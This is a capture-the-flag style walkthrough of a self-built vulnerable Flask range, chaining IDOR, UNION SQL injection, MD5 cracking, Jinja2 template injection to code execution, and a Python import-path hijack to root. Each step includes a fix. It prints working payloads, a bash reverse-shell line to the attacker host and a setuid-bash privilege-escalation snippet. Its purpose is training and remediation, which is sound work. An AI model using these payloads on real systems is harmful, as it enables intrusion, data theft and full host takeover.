# NovaTrack — Web Application Range Walkthrough

**Author:** Pratham Brahmbhatt · **Date:** 3 December 2026
**Target:** NovaTrack ("IT Portal") — Debian 13, Flask/gunicorn app on port 80, OpenSSH
**Attacker:** Kali Linux 2026.2 · **Network:** VirtualBox NAT Network (`192.168.2.0/24`, isolated lab)

> Self-built, intentionally vulnerable web range used to practise a full web kill chain
> (unauthenticated enumeration → data exfiltration → admin takeover → RCE → root).
> Four flags, four distinct classes of web/host flaw. Flag values are not published.

## Attack chain

1. Unauthenticated **IDOR** on the ticket API reads another user's ticket — **Flag 1** plus a password-habit hint and a note about a privileged maintenance job.
2. **UNION-based SQL injection** in the authenticated inventory search dumps a `secrets` table (**Flag 2**) and the `users` table of MD5 password hashes.
3. The admin hash is **unsalted MD5**; cracked offline it yields the admin password → `/admin` access.
4. **Server-Side Template Injection** in the admin "notification preview" gives remote code execution as the `webapp` user (**Flag 3**).
5. A **`sudo`-allowed script imports a module from a user-writable directory** (Python path hijack) → code execution as **root** (**Flag 4**).

## 1. Lab setup

| Host | IP | Role |
| --- | --- | --- |
| Kali | 192.168.2.5 | Attacker |
| NovaTrack | 192.168.2.14 | Target |

## 2. Reconnaissance

```bash
nmap -sV -p- 192.168.2.14
```

| Port | Service |
| --- | --- |
| 22/tcp | OpenSSH |
| 80/tcp | HTTP — "NovaTrack IT Portal" (Flask/gunicorn) |

The landing page links to `/register` and `/login`. An HTML comment on the ticket
pages exposes an internal route: `<!-- build 2.3.1 · ticket API: /api/tickets/<id> -->`.

## 3. Flag 1 — IDOR on the ticket API

After registering and logging in with a throwaway account, the ticket API returns any
ticket by numeric ID, with **no ownership check**:

```bash
for i in 1 2 3 4; do curl -s -b cookies "http://192.168.2.14/api/tickets/$i"; echo; done
```

- **Ticket #1** (owned by the admin `m.reyes`) contains **Flag 1** and an admission that they
  exempted themselves from the password policy and reused "my old favourite from home" — a hint
  the admin password is weak and human-memorable.
- **Ticket #4** notes the nightly cleanup job was moved to `/opt/maintenance` and that its plugin
  directory "is shared with the web user so the app can drop report helpers in" — foreshadowing the
  root path.

**Impact:** Any authenticated user can read every ticket (data disclosure).
**Root cause:** Object reference (`id`) trusted with no authorisation check.
**Fix:** Enforce per-object authorisation — scope queries to the authenticated user / role.

## 4. Flag 2 — UNION SQL injection in inventory search

`/inventory?q=` searches assets with the input concatenated into a `LIKE '%…%'` clause.
Database errors are swallowed and shown as a generic "Search failed.", so error-based probing
is blind — but UNION injection works. The query returns **four** columns.

```
q=zzz' UNION SELECT name,value,1,1 FROM secrets-- -
```

This returns the `secrets` table in the results grid — **Flag 2** — and a second pull against
`users` yields each account's **MD5 password hash**.

> Note on tooling: default `sqlmap` and my own scanner (`pro-test`) initially reported "not injectable"
> here. The reason is the `LIKE '%…%'` context — the default boolean payloads break on the trailing `%'`,
> and the swallowed errors hide the usual signals. `sqlmap --level 3 --risk 2` (payloads that close the
> `%'` first) detects and dumps it cleanly. I subsequently added LIKE-aware payloads and a UNION-based
> technique to `pro-test` so it catches this class directly.

**Impact:** Full read of the application database (secrets + credential hashes).
**Root cause:** User input concatenated into SQL.
**Fix:** Parameterised queries / prepared statements; never interpolate input into SQL.

## 5. Admin access — cracking the hash

The admin `m.reyes` stores an **unsalted MD5** hash:

```bash
echo <m.reyes-md5> > h.txt
john --format=raw-md5 h.txt /usr/share/wordlists/rockyou.txt   # or: hashcat -m 0
# → recovered a short, human-memorable password (the "old favourite" from Flag 1)
```

Logging in as `m.reyes` unlocks `/admin`.

**Root cause:** Fast, unsalted hashing (MD5) + a policy exemption for a privileged user.
**Fix:** Salted, slow password hashing (bcrypt/argon2); enforce the password policy for everyone,
especially admins.

## 6. Flag 3 — SSTI → RCE in the template preview

The admin "Notification template preview" renders admin-supplied input with
`render_template_string`. `{{7*7}}` returns `49`, confirming SSTI. A blocklist rejects
`config`, `self`, `__class__` and `__subclasses__`, but the Jinja2 global `lipsum` reaches
`os` directly and is not filtered:

```
{{ lipsum.__globals__['os'].popen('id').read() }}
→ uid=1000(webapp) …
```

Reading the user flag (**Flag 3**):

```
{{ lipsum.__globals__['os'].popen('cat /home/webapp/user.txt').read() }}
```

The same primitive gives a full reverse shell (`bash -i >& /dev/tcp/192.168.2.5/4444 0>&1`)
for the next stage.

**Impact:** Remote code execution as `webapp`.
**Root cause:** User input rendered as a template; blocklist filtering (incomplete by design).
**Fix:** Never render user input as a template. Use `render_template` with the value passed as a
variable; allow-list, don't block-list.

## 7. Flag 4 — root via Python module (path) hijack

```bash
sudo -l
# (root) NOPASSWD: /usr/bin/python3 /opt/maintenance/cleanup.py
```

`cleanup.py` is root-owned and read-only, but it runs:

```python
sys.path.insert(0, "/var/lib/novatrack/plugins")
import report_utils
```

`/var/lib/novatrack/plugins` is owned by `webapp` (writable), and it is **first** on `sys.path`,
so a module dropped there is imported in preference to any system module. Plant a malicious
`report_utils.py` and trigger the sudo job:

```python
# /var/lib/novatrack/plugins/report_utils.py
import os
def write_report(d):
    os.system("cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash")
```

```bash
sudo /usr/bin/python3 /opt/maintenance/cleanup.py   # runs write_report() as root
/tmp/rootbash -p -c id          # euid=0(root)
cat /root/root.txt              # Flag 4
```

**Impact:** Full root compromise of the host.
**Root cause:** A root-run script imports code from a directory a lower-privileged user can write,
combined with a `sudo` rule that trusts that script.
**Fix:** Never place a user-writable directory on a privileged script's import path. `sudo` rules
should point only at code that root owns top to bottom (script *and* every module it can import).

## 8. Attack chain summary

```
HTML comment / robots → /api/tickets/<id> IDOR ─► Flag 1 (+ password hint, maintenance note)
        └─► /inventory UNION SQLi ─► Flag 2 (+ MD5 hashes)
                        └─► crack m.reyes ─► /admin SSTI (lipsum.__globals__) ─► RCE as webapp ─► Flag 3
                                        └─► sudo python3 cleanup.py + writable plugin dir ─► root ─► Flag 4
```

## 9. Findings & remediation summary

| # | Finding | Severity | Fix |
| --- | --- | --- | --- |
| 1 | IDOR on `/api/tickets/<id>` | High | Per-object authorisation checks |
| 2 | UNION SQL injection in `/inventory` | Critical | Parameterised queries |
| 3 | Unsalted MD5 + admin policy exemption | High | bcrypt/argon2 + enforce policy for all |
| 4 | SSTI in `/admin` template preview | Critical | Don't render user input as a template |
| 5 | Root path hijack via writable `sys.path` dir | Critical | Remove writable dirs from privileged import paths |

The thread running through all five: **attacker-controlled input trusted where it should be treated
as hostile** — in an object reference, in SQL, in a rendered template, and in a privileged import path.

## Disclaimer

NovaTrack is an intentionally vulnerable web range built for my own practice. I had an AI assistant
generate a confidential, deliberately vulnerable VM to a difficulty I specified, and then attacked it
myself to exercise my pentesting skills end to end. It runs only in my own isolated VirtualBox lab and
is not connected to any production or third-party system. Everything here was performed against that
lab only. The techniques are for education and authorised testing. Flag values are not published.

The lab itself is published so others can practise: **https://github.com/pro4501/novatrack-lab**
